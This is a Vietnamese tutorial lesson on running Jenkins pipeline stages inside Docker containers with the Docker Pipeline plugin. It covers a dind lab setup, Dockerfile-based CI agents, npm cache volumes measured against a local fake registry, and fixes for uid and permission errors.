<p>Cú pháp này đến từ plugin (phần mở rộng) <strong>Docker Pipeline</strong>, mã <code>docker-workflow</code>. Đọc mã nguồn của nó, một khối <code>agent</code> Docker đi qua năm bước:</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">1</span><span class="lz-t">Xin agent</span><span class="lz-d">Theo label, như mọi pipeline.</span></div>
<div class="lz-step"><span class="lz-k">2</span><span class="lz-t">Chuẩn bị ảnh</span><span class="lz-d">Kéo ảnh về, hoặc build từ Dockerfile của bạn.</span></div>
<div class="lz-step"><span class="lz-k">3</span><span class="lz-t">docker run … cat</span><span class="lz-d">Bật container chạy nền. Lệnh <code>cat</code> đứng chờ mãi để container không tắt.</span></div>
<div class="lz-step"><span class="lz-k">4</span><span class="lz-t">docker exec</span><span class="lz-d">Mỗi bước <code>sh</code> được đưa vào container đang chờ đó.</span></div>
<div class="lz-step"><span class="lz-k">5</span><span class="lz-t">stop rồi rm</span><span class="lz-d">Hết khối thì dừng và xoá container.</span></div>
</div>
<p>Để <em>thấy</em> lệnh ở bước 3, ta viết một bản mô phỏng đọc chính Jenkinsfile của bài. Tạo thư mục <code>jgc-lab/b31</code>, lưu thành <code>01-lenh-docker-run.mjs</code>:</p>
<pre><code class="language-javascript">// MÔ PHỎNG: đọc khối agent trong Jenkinsfile và in lệnh docker run mà plugin Docker Pipeline sẽ dựng.
// Thứ tự cờ theo mã nguồn jenkinsci/docker-workflow-plugin (DockerClient.run, WithContainerStep).
import fs from 'node:fs';

const tep = process.argv[2] ?? 'Jenkinsfile.node';
const ma = fs.readFileSync(new URL(tep, import.meta.url), 'utf8');
const lay = (ten) =&gt; ma.match(new RegExp(&#96;&#92;&#92;b&#36;{ten} '([^']*)'&#96;))?.[1];

const anh = lay('image') ?? &#96;&lt;ảnh build từ &#36;{lay('dir') ?? '.'}/Dockerfile&gt;&#96;;
const args = lay('args');
const uid = '1000:1000'; // user jenkins trong ảnh jenkins/ssh-agent
const ws = '/home/jenkins/agent/workspace/labflow';
const tam = &#96;&#36;{ws}@tmp&#96;;
const bien = lay('npm_config_cache') ?? ma.match(/npm_config_cache = '([^']*)'/)?.[1];

// kichBan: agent có chạy trong container không, và daemon có biết container đó không
function lenh(kichBan) {
  const p = ['docker run -t -d', &#96;-u &#36;{uid}&#96;];
  if (args) p.push(args);
  p.push(&#96;-w &#36;{ws}&#96;);
  if (kichBan === 'cung-daemon') p.push('--volumes-from &lt;id container agent&gt;');
  else p.push(&#96;-v &#36;{ws}:&#36;{ws}:rw,z&#96;, &#96;-v &#36;{tam}:&#36;{tam}:rw,z&#96;);
  p.push(&#96;-e BUILD_NUMBER=******&#36;{bien ? ' -e npm_config_cache=******' : ''} …&#96;);
  p.push(&#96;&#36;{anh} cat&#96;);
  return p.join('&#92;n    ');
}

console.log('MÔ PHỎNG (không phải Jenkins/Docker thật) — thứ tự cờ theo mã nguồn docker-workflow-plugin');
console.log(&#96;== &#36;{tep}&#96;);
for (const [ten, k] of [
  ['A. agent chạy thẳng trên máy có Docker', 'may-that'],
  ['B. agent là container, daemon BIẾT container đó (gắn docker.sock của máy)', 'cung-daemon'],
  ['C. agent là container, daemon RIÊNG (dind) không biết nó', 'dind'],
]) {
  console.log(&#96;--- &#36;{ten}&#96;);
  console.log(&#96;  &#36;{lenh(k)}&#96;);
}
console.log('--- sau đó: mỗi bước sh chạy bằng docker exec vào container này; hết khối thì docker stop rồi docker rm -f');</code></pre>
<p>Đặt cạnh nó tệp <code>Jenkinsfile</code> ở phần "Agent từ Dockerfile" bên dưới, rồi chạy <code>node 01-lenh-docker-run.mjs Jenkinsfile</code>. Output trên máy soạn:</p>
<div class="out">MÔ PHỎNG (không phải Jenkins/Docker thật) — thứ tự cờ theo mã nguồn docker-workflow-plugin
== Jenkinsfile
--- A. agent chạy thẳng trên máy có Docker
  docker run -t -d
    -u 1000:1000
    -v labflow-npm:/npm-cache
    -w /home/jenkins/agent/workspace/labflow
    -v /home/jenkins/agent/workspace/labflow:/home/jenkins/agent/workspace/labflow:rw,z
    -v /home/jenkins/agent/workspace/labflow@tmp:/home/jenkins/agent/workspace/labflow@tmp:rw,z
    -e BUILD_NUMBER=****** -e npm_config_cache=****** …
    &lt;ảnh build từ ci-agent/Dockerfile&gt; cat
--- B. agent là container, daemon BIẾT container đó (gắn docker.sock của máy)
  docker run -t -d
    -u 1000:1000
    -v labflow-npm:/npm-cache
    -w /home/jenkins/agent/workspace/labflow
    --volumes-from &lt;id container agent&gt;
    -e BUILD_NUMBER=****** -e npm_config_cache=****** …
    &lt;ảnh build từ ci-agent/Dockerfile&gt; cat
--- C. agent là container, daemon RIÊNG (dind) không biết nó
  docker run -t -d
    -u 1000:1000
    -v labflow-npm:/npm-cache
    -w /home/jenkins/agent/workspace/labflow
    -v /home/jenkins/agent/workspace/labflow:/home/jenkins/agent/workspace/labflow:rw,z
    -v /home/jenkins/agent/workspace/labflow@tmp:/home/jenkins/agent/workspace/labflow@tmp:rw,z
    -e BUILD_NUMBER=****** -e npm_config_cache=****** …
    &lt;ảnh build từ ci-agent/Dockerfile&gt; cat
--- sau đó: mỗi bước sh chạy bằng docker exec vào container này; hết khối thì docker stop rồi docker rm -f</div>
<p>Mô phỏng giữ đúng <a href="https://github.com/jenkinsci/docker-workflow-plugin/blob/master/src/main/java/org/jenkinsci/plugins/docker/workflow/client/DockerClient.java">thứ tự cờ trong mã nguồn</a>. Nó <strong>bỏ qua</strong>: đa số biến môi trường (dấu <code>…</code>), việc kéo/build ảnh, Windows. Bốn điều đáng đọc:</p>
<table>
<thead><tr><th>Trong lệnh</th><th>Nghĩa</th><th>Hệ quả</th></tr></thead>
<tbody>
<tr><td><code>-u 1000:1000</code></td><td>Chạy bằng uid (số định danh người dùng) và gid của user trên agent, lấy bằng <code>id -u</code>, <code>id -g</code></td><td>Trong container bạn thường <em>không</em> phải root. Gốc của nhiều lỗi quyền.</td></tr>
<tr><td><code>args</code> chèn ngay sau <code>-u</code></td><td>Chuỗi <code>args</code> của bạn đi nguyên vào lệnh</td><td>Ai sửa được Jenkinsfile thì chọn được cờ <code>docker run</code>.</td></tr>
<tr><td><code>-v ws:ws</code> hoặc <code>--volumes-from</code></td><td>Gắn workspace vào <em>cùng đường dẫn</em></td><td>Tệp build ra vẫn nằm lại trên agent.</td></tr>
<tr><td><code>cat</code> ở cuối</td><td>Lệnh chính của container</td><td>Ảnh có ENTRYPOINT (lệnh vào cố định) không chạy tiếp lệnh được đưa vào sẽ hỏng.</td></tr>
</tbody>
</table>
<p>Lỗi cuối có câu rõ trong mã nguồn: <em>"The container started but didn't run the expected command"</em> (container đã bật nhưng không chạy lệnh mong đợi). Câu đó gợi ý thêm <code>--entrypoint=''</code> vào <code>args</code>. Ảnh cũng phải có shell <code>sh</code>, vì bước <code>sh</code> chạy bên trong nó.</p>
<p>Khác nhau giữa B và C ở output: nếu agent là container, plugin hỏi daemon xem container đó có những volume nào. Daemon riêng không biết nó, lệnh hỏi thất bại, plugin coi như không có volume và quay về <code>-v đường-dẫn:đường-dẫn</code>. Đường dẫn bên trái được hiểu <strong>trên hệ tệp của daemon</strong>, không phải của agent. Tài liệu plugin nói thẳng: daemon và agent phải dùng chung hệ tệp. Lab dưới đây thoả điều đó bằng một volume chung.</p>

<h3>Chuẩn bị lab: cho agent dùng được Docker</h3>
<p>Lab 0.1 cố ý để agent không có Docker. Giờ ta thêm một daemon <em>riêng</em> kiểu <strong>dind</strong> (Docker in Docker, Docker chạy trong một container), theo ý của trang cài đặt Jenkins bằng Docker. Làm vậy agent Jenkins không phải cầm <code>docker.sock</code> của máy bạn.</p>
<div class="callout danger"><p>Điều đó chỉ đúng với <em>agent Jenkins</em>, không đúng với cả lab: <code>compose.yaml</code> của bài 0.1 đã gắn <code>/var/run/docker.sock</code> của máy thật vào dịch vụ <code>runner</code> (GitLab Runner). Runner đang cầm socket đó, nên job nó nhận có thể chạm tới daemon chính của máy bạn, tới mức nào tuỳ cấu hình runner. Chỉ cho nó chạy mã của chính bạn.</p></div>
<div class="callout warn"><p><strong>Tắt <code>agent2</code> trước khi làm bài.</strong> Ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-2-controller-agent">bài 1.2</a> bạn đã tạo <code>agent2</code> cũng mang nhãn <code>linux</code>. Nếu nó còn online, <code>label 'linux'</code> có thể đưa build Docker sang đó, nơi không chắc có Docker, cấu hình dind hay chung volume <code>agent_workspace</code>, thế là lỗi lúc có lúc không. Dừng tiến trình của nó (Ctrl+C) hoặc đánh dấu node tạm offline. Muốn giữ cả hai online thì thêm nhãn <code>docker</code> cho riêng <code>agent1</code> và đổi <code>label 'linux'</code> trong các Jenkinsfile của bài thành <code>label 'docker'</code>.</p></div>
<p>Bước 1: thay nội dung <code>jgc-lab/lab/agent/Dockerfile</code> bằng bản sau. Mới có dòng <code>FROM docker:…-cli</code> và hai dòng <code>COPY</code> cuối (client và buildx, bộ dựng ảnh):</p>
<pre><code class="language-text">FROM docker:29.10.1-cli AS docker-cli
FROM node:22-bookworm-slim AS node

FROM jenkins/ssh-agent:9.9.0-jdk21
RUN apt-get update &#92;
 &amp;&amp; apt-get install -y --no-install-recommends git curl &#92;
 &amp;&amp; rm -rf /var/lib/apt/lists/*
COPY --from=node /usr/local/bin/node /usr/local/bin/node
COPY --from=node /usr/local/lib/node_modules /usr/local/lib/node_modules
RUN ln -s /usr/local/lib/node_modules/npm/bin/npm-cli.js /usr/local/bin/npm
COPY --from=docker-cli /usr/local/bin/docker /usr/local/bin/docker
COPY --from=docker-cli /usr/local/libexec/docker/cli-plugins/docker-buildx /usr/local/libexec/docker/cli-plugins/docker-buildx</code></pre>
<p>Bước 2: tạo <code>jgc-lab/lab/compose.docker.yaml</code>. Đây là tệp <em>chồng thêm</em> lên <code>compose.yaml</code> của lab:</p>
<pre><code class="language-yaml">services:
  dind:
    image: docker:29.10.1-dind
    privileged: true
    restart: unless-stopped
    environment:
      DOCKER_TLS_CERTDIR: /certs
    volumes:
      - docker_certs:/certs/client
      - agent_workspace:/home/jenkins/agent
      - dind_data:/var/lib/docker
    networks:
      default:
        aliases: [docker]

  agent:
    environment:
      DOCKER_HOST: tcp://docker:2376
      DOCKER_CERT_PATH: /certs/client
      DOCKER_TLS_VERIFY: "1"
    volumes:
      - docker_certs:/certs/client:ro
      - agent_workspace:/home/jenkins/agent
    depends_on: [dind]

volumes:
  docker_certs:
  agent_workspace:
  dind_data:</code></pre>
<table>
<thead><tr><th>Dòng</th><th>Vì sao</th></tr></thead>
<tbody>
<tr><td><code>privileged: true</code> (chế độ đặc quyền)</td><td>Trang Jenkins ghi: chạy Docker trong Docker hiện cần quyền đặc quyền. Đây là quyền rất lớn, xem phần docker.sock.</td></tr>
<tr><td><code>aliases: [docker]</code> + <code>DOCKER_HOST</code></td><td>Agent gọi daemon bằng tên <code>docker</code> qua TLS (đường truyền mã hoá, hai bên kiểm chứng chỉ).</td></tr>
<tr><td><code>docker_certs</code></td><td>dind tự sinh chứng chỉ; agent chỉ đọc (<code>:ro</code>).</td></tr>
<tr><td><code>agent_workspace</code> ở cả hai</td><td>Cùng một đường dẫn <code>/home/jenkins/agent</code> ⇒ <code>-v ws:ws</code> trỏ đúng tệp.</td></tr>
<tr><td><code>dind_data</code></td><td>Giữ ảnh và volume cache khi container dind bị tạo lại.</td></tr>
</tbody>
</table>
<p>Bước 3: lưu <code>bat-docker.sh</code> vào <code>jgc-lab/lab</code> rồi chạy <code>bash bat-docker.sh</code> (Windows: trong WSL):</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Chạy trong jgc-lab/lab. Bật thêm daemon Docker riêng (dind) cho agent.
set -euo pipefail
export COMPOSE_FILE=compose.yaml:compose.docker.yaml

docker compose up -d --build
docker compose ps
echo "--- agent (user jenkins) nói chuyện được với daemon dind?"
docker compose exec --user jenkins agent docker version
echo "--- user jenkins ghi được vào thư mục làm việc?"
docker compose exec --user jenkins agent sh -c 'touch /home/jenkins/agent/.ghi-thu &amp;&amp; ls -ld /home/jenkins/agent'</code></pre>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không dùng Docker cho khoá này) — trên máy bạn, cần thấy:</strong> <code>docker compose ps</code> có thêm dịch vụ <code>dind</code>; <code>docker version</code> in cả phần Client lẫn Server; <code>ls -ld</code> cho thấy thư mục thuộc <code>jenkins</code>. Nếu <code>touch</code> bị từ chối, chạy <code>docker compose exec agent chown 1000:1000 /home/jenkins/agent</code>. Container agent đã được tạo lại nên <strong>host key đổi</strong>: dán khoá mới vào node <code>agent1</code> như bài 0.1. dind cần một lúc để khởi động: nếu lệnh đầu báo chưa kết nối được daemon, đợi rồi chạy lại script. Từ giờ, trước mỗi lệnh <code>docker compose up</code> hãy <code>export COMPOSE_FILE</code> như trong script; quên là agent bị tạo lại không còn cấu hình Docker. Cuối cùng vào Manage Jenkins → Plugins, cài <strong>Docker Pipeline</strong>. <strong>Đạt khi:</strong> <code>agent1</code> online và lệnh <code>docker version</code> không báo lỗi.</p></div>
<p>Trước khi chạy, tôi soát tệp bằng <code>05-kiem.mjs</code> (đọc YAML bằng js-yaml, chạy shellcheck). Output chạy thật:</p>
<div class="out">compose.docker.yaml đọc được; khoá cấp cao: services, volumes
dịch vụ: dind, agent
volume workspace dùng chung: dind + agent
dịch vụ chạy privileged: dind
dịch vụ công bố cổng ra máy: 0
shellcheck bat-docker.sh, 03-cache-khong-ghi-duoc.sh: 0 cảnh báo</div>

<h3>Chạy thử từng bước 1: build trong ảnh node:22</h3>
<p>Đây là cách ngắn nhất. Tạo nhánh <code>bai-3-1</code> trong repo LabFlow, thay <code>Jenkinsfile</code> bằng nội dung sau (lưu thêm một bản tên <code>Jenkinsfile.node</code> ở <code>b31</code>):</p>
<pre><code class="language-text">pipeline {
  agent {
    docker {
      image 'node:22-bookworm-slim'
      label 'linux'
    }
  }
  stages {
    stage('Moi truong') {
      steps {
        sh 'id; echo "HOME=$HOME"; node --version; pwd'
      }
    }
    stage('Test') {
      steps {
        sh 'npm ci'
        sh './ci/test.sh'
      }
    }
    stage('Smoke') {
      steps {
        sh './ci/smoke.sh'
      }
    }
  }
}</code></pre>
<p>Cùng script mô phỏng, chạy <code>node 01-lenh-docker-run.mjs Jenkinsfile.node</code>: không có <code>args</code> nên không có cache nào được gắn.</p>
<div class="out">MÔ PHỎNG (không phải Jenkins/Docker thật) — thứ tự cờ theo mã nguồn docker-workflow-plugin
== Jenkinsfile.node
--- A. agent chạy thẳng trên máy có Docker
  docker run -t -d
    -u 1000:1000
    -w /home/jenkins/agent/workspace/labflow
    -v /home/jenkins/agent/workspace/labflow:/home/jenkins/agent/workspace/labflow:rw,z
    -v /home/jenkins/agent/workspace/labflow@tmp:/home/jenkins/agent/workspace/labflow@tmp:rw,z
    -e BUILD_NUMBER=****** …
    node:22-bookworm-slim cat
--- B. agent là container, daemon BIẾT container đó (gắn docker.sock của máy)
  docker run -t -d
    -u 1000:1000
    -w /home/jenkins/agent/workspace/labflow
    --volumes-from &lt;id container agent&gt;
    -e BUILD_NUMBER=****** …
    node:22-bookworm-slim cat
--- C. agent là container, daemon RIÊNG (dind) không biết nó
  docker run -t -d
    -u 1000:1000
    -w /home/jenkins/agent/workspace/labflow
    -v /home/jenkins/agent/workspace/labflow:/home/jenkins/agent/workspace/labflow:rw,z
    -v /home/jenkins/agent/workspace/labflow@tmp:/home/jenkins/agent/workspace/labflow@tmp:rw,z
    -e BUILD_NUMBER=****** …
    node:22-bookworm-slim cat
--- sau đó: mỗi bước sh chạy bằng docker exec vào container này; hết khối thì docker stop rồi docker rm -f</div>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không có Jenkins) — trên máy bạn, cần thấy:</strong> log có dòng bật container; stage đầu in <code>uid=1000</code>, một <code>HOME</code> và Node bản v22; stage Test xanh. Stage <strong>Smoke đỏ</strong>, vì <code>ci/smoke.sh</code> cần <code>curl</code> mà ảnh <code>-slim</code> không kèm. <strong>Đạt khi:</strong> bạn tìm được trong Console Output dòng báo không thấy <code>curl</code>.</p></div>
<p>Đây là lỗi tốt để gặp một lần: ảnh chỉ có đúng những gì ảnh có. Công cụ trên agent (agent của lab có <code>curl</code>) <em>không</em> đi theo vào container.</p>
<p>Các tuỳ chọn bạn sẽ thấy trong dự án, theo trang Pipeline Syntax:</p>
<table>
<thead><tr><th>Tuỳ chọn</th><th>Làm gì</th><th>Có ở</th></tr></thead>
<tbody>
<tr><td><code>image</code></td><td>Tên ảnh để chạy</td><td>docker</td></tr>
<tr><td><code>dir</code>, <code>filename</code></td><td>Thư mục chứa Dockerfile, tên tệp nếu không phải <code>Dockerfile</code></td><td>dockerfile</td></tr>
<tr><td><code>additionalBuildArgs</code></td><td>Cờ thêm cho <code>docker build</code></td><td>dockerfile</td></tr>
<tr><td><code>label</code></td><td>Chạy trên agent có nhãn này</td><td>cả hai</td></tr>
<tr><td><code>args</code></td><td>Cờ đưa thẳng vào <code>docker run</code></td><td>cả hai</td></tr>
<tr><td><code>reuseNode</code></td><td>Ở agent mức stage: dùng lại node và workspace của pipeline. Mặc định <code>false</code></td><td>cả hai</td></tr>
<tr><td><code>registryUrl</code>, <code>registryCredentialsId</code></td><td>Registry (kho ảnh) riêng và tài khoản để đăng nhập</td><td>cả hai</td></tr>
<tr><td><code>alwaysPull</code></td><td>Luôn kéo lại ảnh dù máy đã có</td><td>docker</td></tr>
</tbody>
</table>
<p>Ghim phiên bản ảnh. <code>node</code> trần nghĩa là <code>latest</code>, hôm nay một bản, tháng sau bản khác. Muốn chặt hơn nữa thì ghim digest (mã băm nội dung ảnh), xem <a href="/courses/docker/learn?lessonSlug=dk-3-2-tag-digest">Docker 3.2</a>.</p>

<h3>Chạy thử từng bước 2: agent từ Dockerfile</h3>
<p>Khi ảnh có sẵn thiếu một thứ, đừng <code>apt-get install</code> trong pipeline (bạn đang không phải root, và lần nào cũng cài lại). Viết một Dockerfile <em>cho CI</em>, khác với Dockerfile đóng gói app. Tệp <code>ci-agent/Dockerfile</code>:</p>
<pre><code class="language-text">FROM node:22-bookworm-slim
RUN apt-get update &#92;
 &amp;&amp; apt-get install -y --no-install-recommends curl &#92;
 &amp;&amp; rm -rf /var/lib/apt/lists/*
RUN mkdir -p /npm-cache &amp;&amp; chown 1000:1000 /npm-cache</code></pre>
<p>Và <code>Jenkinsfile</code>:</p>
<pre><code class="language-text">pipeline {
  agent {
    dockerfile {
      dir 'ci-agent'
      label 'linux'
      args '-v labflow-npm:/npm-cache'
    }
  }
  environment {
    npm_config_cache = '/npm-cache'
  }
  stages {
    stage('Test') {
      steps {
        sh 'npm ci'
        sh './ci/test.sh'
      }
    }
    stage('Smoke') {
      steps {
        sh './ci/smoke.sh'
      }
    }
  }
}</code></pre>
<table>
<thead><tr><th>Dòng</th><th>Đọc thành tiếng Việt</th></tr></thead>
<tbody>
<tr><td><code>dir 'ci-agent'</code></td><td>Dockerfile ở thư mục này. Thư mục nhỏ thì build ảnh nhanh và không lôi cả repo vào.</td></tr>
<tr><td><code>args '-v labflow-npm:/npm-cache'</code></td><td>Gắn volume tên <code>labflow-npm</code>. Chưa có thì Docker tự tạo.</td></tr>
<tr><td><code>npm_config_cache</code></td><td>npm đọc mọi biến bắt đầu bằng <code>npm_config_</code> như cấu hình, nên cache chuyển sang <code>/npm-cache</code>.</td></tr>
<tr><td><code>chown 1000:1000</code></td><td>Cho đúng uid của agent được ghi. Agent công ty có uid khác thì đổi số theo <code>id -u</code>.</td></tr>
</tbody>
</table>
<p>Theo trang Pipeline Syntax, <code>agent { dockerfile }</code> cần Jenkinsfile lấy từ Git (Multibranch, hoặc "Pipeline script from SCM"), vì Jenkins phải có mã mới build được ảnh. Dạng ngắn <code>agent { dockerfile true }</code> lấy <code>Dockerfile</code> ở gốc repo, tức là <code>Dockerfile</code> đóng gói app của LabFlow: ảnh đó dùng <code>USER node</code> và đặt <code>NODE_ENV=production</code>, không phải thứ bạn muốn để chạy test.</p>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không có Jenkins) — trên máy bạn, cần thấy:</strong> lần đầu log có các bước build ảnh; cả Test lẫn Smoke xanh. Chạy lần hai, các tầng ảnh được lấy từ cache của daemon. LabFlow chưa có thư viện phụ thuộc nên <code>npm ci</code> gần như không tải gì; phép đo cache nằm ở phần sau. <strong>Đạt khi:</strong> build xanh hai lần liền, và <code>docker compose exec --user jenkins agent docker volume ls</code> có <code>labflow-npm</code>.</p></div>

<h3>Cache: vì sao build nào cũng tải lại</h3>
<p>Container sạch là ưu điểm, nhưng sạch cả cache. Theo tài liệu npm, cache mặc định ở <code>~/.npm</code>; <code>~</code> này nằm trong container nên mất cùng container. Còn <code>npm ci</code> thì xoá <code>node_modules</code> cũ trước khi cài, nên thứ đáng giữ là <strong>cache tải gói</strong>, không phải <code>node_modules</code>.</p>
<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Không volume</div><div class="lz-nsub">container mới → cache rỗng → tải từ registry → container bị xoá, cache mất theo</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Có volume, lần đầu</div><div class="lz-nsub">cache rỗng → tải từ registry → ghi vào volume</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Có volume, lần sau</div><div class="lz-nsub">container mới, volume cũ → lấy từ cache, kiểm mã băm trong lockfile</div></div></div>
</div>
<p>Đo được ngay, không cần Docker: dùng <strong>npm thật</strong> và một registry giả trên máy bạn, mỗi "build" là một workspace mới. "Container mới không volume" được đóng vai bằng một thư mục cache mới. Tệp <code>02-cache-npm.mjs</code>:</p>
<pre><code class="language-javascript">// npm THẬT + một registry GIẢ trên 127.0.0.1: đếm số lần phải tải gói, có và không giữ cache.
import http from 'node:http';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import crypto from 'node:crypto';
import { execFile } from 'node:child_process';
import { promisify } from 'node:util';

const chay = promisify(execFile);
const CONG = 20420;
const goc = fs.mkdtempSync(path.join(os.tmpdir(), 'jgc31-'));
const thu = (...p) =&gt; { const d = path.join(goc, ...p); fs.mkdirSync(d, { recursive: true }); return d; };
for (const f of ['npmrc-user', 'npmrc-global']) fs.writeFileSync(path.join(goc, f), '');

// Môi trường sạch: không đọc cấu hình npm thật của máy, không gọi mạng ngoài
const env = {
  PATH: process.env.PATH, HOME: thu('home'),
  npm_config_userconfig: path.join(goc, 'npmrc-user'),
  npm_config_globalconfig: path.join(goc, 'npmrc-global'),
  npm_config_registry: &#96;http://127.0.0.1:&#36;{CONG}/&#96;,
  npm_config_audit: 'false', npm_config_fund: 'false', npm_config_update_notifier: 'false',
};
const npm = (args, cwd) =&gt; chay('npm', args, { cwd, env, timeout: 15000 });

// 1. Đóng gói một thư viện nhỏ
const lib = thu('lib');
fs.writeFileSync(path.join(lib, 'package.json'), JSON.stringify({ name: 'lich-lab', version: '1.0.0' }));
fs.writeFileSync(path.join(lib, 'index.js'), 'module.exports = () =&gt; "A1";&#92;n');
const { stdout } = await npm(['pack', '--pack-destination', thu('goi')], lib);
const tgz = fs.readFileSync(path.join(goc, 'goi', stdout.trim().split('&#92;n').pop()));
const integrity = 'sha512-' + crypto.createHash('sha512').update(tgz).digest('base64');

// 2. Registry giả, đếm số lần bị hỏi tệp .tgz
let soTai = 0;
const registry = http.createServer((req, res) =&gt; {
  if (req.url.endsWith('.tgz')) { soTai++; res.end(tgz); return; }
  res.setHeader('content-type', 'application/json');
  res.end(JSON.stringify({
    name: 'lich-lab', 'dist-tags': { latest: '1.0.0' },
    versions: { '1.0.0': { name: 'lich-lab', version: '1.0.0',
      dist: { tarball: &#96;http://127.0.0.1:&#36;{CONG}/lich-lab/-/lich-lab-1.0.0.tgz&#96;, integrity } } },
  }));
});
await new Promise((ok) =&gt; registry.listen(CONG, '127.0.0.1', ok));

try {
  // 3. Dự án phụ thuộc vào thư viện đó, tạo tệp khoá một lần
  const mau = thu('mau');
  fs.writeFileSync(path.join(mau, 'package.json'),
    JSON.stringify({ name: 'thu', version: '1.0.0', dependencies: { 'lich-lab': '1.0.0' } }));
  await npm(['install', '--package-lock-only', '--cache', thu('cache-tao-khoa')], mau);

  // Một "build" = bản sao sạch của dự án (workspace mới) rồi npm ci
  let so = 0;
  async function build(cache) {
    const ws = thu(&#96;ws&#36;{++so}&#96;);
    for (const f of ['package.json', 'package-lock.json']) fs.copyFileSync(path.join(mau, f), path.join(ws, f));
    const truoc = soTai;
    await npm(['ci', '--cache', cache], ws);
    return soTai - truoc;
  }

  console.log('--- không volume: mỗi container bắt đầu với cache rỗng');
  for (const i of [1, 2, 3]) console.log(&#96;build &#36;{i}: tải &#36;{await build(thu(&#96;container-moi-&#36;{i}&#96;))} gói&#96;);
  console.log('--- có volume: ba build dùng chung một thư mục cache');
  const volume = thu('volume-labflow-npm');
  for (const i of [1, 2, 3]) console.log(&#96;build &#36;{i}: tải &#36;{await build(volume)} gói&#96;);
  console.log(&#96;tổng số lần registry bị hỏi tệp .tgz: &#36;{soTai}&#96;);
} finally {
  registry.close();
  fs.rmSync(goc, { recursive: true, force: true });
}</code></pre>
<p>Chạy <code>node 02-cache-npm.mjs</code> (macOS, Linux hoặc WSL; dùng cổng 20420). Đo trên máy soạn (macOS arm64, Node 26.8.1, npm 11.19.0):</p>
<div class="out">--- không volume: mỗi container bắt đầu với cache rỗng
build 1: tải 1 gói
build 2: tải 1 gói
build 3: tải 1 gói
--- có volume: ba build dùng chung một thư mục cache
build 1: tải 1 gói
build 2: tải 0 gói
build 3: tải 0 gói
tổng số lần registry bị hỏi tệp .tgz: 4</div>
<p>Không volume: build nào cũng tải. Có volume: tải một lần. Ở đây chỉ một gói nhỏ nên ta đếm <em>số lần tải</em>, không đo giây. Dự án của bạn nhanh hơn bao nhiêu thì phải đo trên chính nó.</p>
<p>Ba điều đi kèm:</p>
<ul>
<li>Volume nằm trên <em>daemon của agent đó</em>. Build rơi sang agent khác thì gặp cache khác.</li>
<li>Cache không phải artifact (tệp kết quả): xoá đi chỉ làm build chậm lại, không được làm build sai. Xem <a href="/courses/github-actions/learn?lessonSlug=ga-5-1-cache-mua-gi">GitHub Actions 5.1</a>.</li>
<li>Job nào gắn được volume thì <em>ghi</em> được vào nó. Đừng cho build của mã chưa tin cậy chung cache với build phát hành.</li>
</ul>

<h3>Lỗi quyền trên volume cache</h3>
<p>Nhiều người thử thêm thẳng <code>args '-v labflow-npm:/npm-cache'</code> vào ảnh <code>node</code> có sẵn. Thư mục <code>/npm-cache</code> không có trong ảnh, nên volume mới thuộc <code>root</code>. Build lại chạy bằng uid 1000, không ghi được. Ta dựng lại <em>loại</em> lỗi này bằng một thư mục bị tước quyền ghi (không phải Docker), tệp <code>03-cache-khong-ghi-duoc.sh</code>:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Dựng lại LOẠI lỗi "volume thuộc root, build chạy bằng uid thường" mà không cần Docker:
# đưa cho npm một thư mục cache mà user hiện tại không được ghi.
set -euo pipefail
tam="$(mktemp -d)"
trap 'chmod -R u+w "$tam"; rm -rf "$tam"' EXIT
cd "$tam"
: &gt; npmrc-user
: &gt; npmrc-global
export npm_config_userconfig="$tam/npmrc-user" npm_config_globalconfig="$tam/npmrc-global"
export npm_config_audit=false npm_config_fund=false npm_config_update_notifier=false
export npm_config_registry=http://127.0.0.1:20421/ npm_config_fetch_retries=0

mkdir du-an goi cache
cd du-an
echo '{ "name": "thu", "version": "1.0.0" }' &gt; package.json
echo '{ "name": "lich-lab", "version": "1.0.0" }' &gt; ../goi/package.json
npm pack ../goi --cache "$tam/cache-tam" &gt; /dev/null 2&gt;&amp;1

chmod 500 "$tam/cache"   # r-x: đọc được, KHÔNG ghi được
node -p '"quyền thư mục cache: " + (require("node:fs").statSync("../cache").mode &amp; 0o777).toString(8)'
npm install ./lich-lab-1.0.0.tgz --cache "$tam/cache" &gt; loi.log 2&gt;&amp;1 &amp;&amp; ma=0 || ma=$?
grep -E '^npm error (code|syscall) ' loi.log || true
echo "mã thoát: $ma"

echo "--- trả quyền ghi, chạy lại đúng lệnh đó"
chmod 700 "$tam/cache"
npm install ./lich-lab-1.0.0.tgz --cache "$tam/cache" &gt; /dev/null 2&gt;&amp;1 &amp;&amp; echo "mã thoát: 0"</code></pre>
<p>Chạy <code>chmod +x 03-cache-khong-ghi-duoc.sh &amp;&amp; ./03-cache-khong-ghi-duoc.sh</code>:</p>
<div class="out">quyền thư mục cache: 500
npm error code EACCES
npm error syscall mkdir
mã thoát: 243
--- trả quyền ghi, chạy lại đúng lệnh đó
mã thoát: 0</div>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — gặp <code>EACCES</code> thì thêm <code>args '-u root'</code>.</strong> Hết đỏ thật, nhưng tệp build ra trong workspace thuộc root. Build sau chạy bằng uid thường không xoá nổi, và mã trong repo giờ chạy với quyền root trong container. Cách đúng: tạo sẵn thư mục cache trong Dockerfile và <code>chown</code> cho uid của agent. Volume đã lỡ tạo sai chủ thì xoá đi cho tạo lại: <code>docker compose exec --user jenkins agent docker volume rm labflow-npm</code>.</p></div>
<p>Cùng họ lỗi: uid của agent không có trong ảnh (ví dụ agent uid 1001 còn ảnh chỉ biết uid 1000). Khi đó <code>HOME</code> thường là <code>/</code>, công cụ nào ghi vào <code>~</code> sẽ báo không có quyền. Bước <code>sh 'id; echo "HOME=$HOME"'</code> ở <code>Jenkinsfile.node</code> chính là để soi điều này.</p>

<h3>Maven, nhiều ảnh trong một pipeline, và reuseNode</h3>
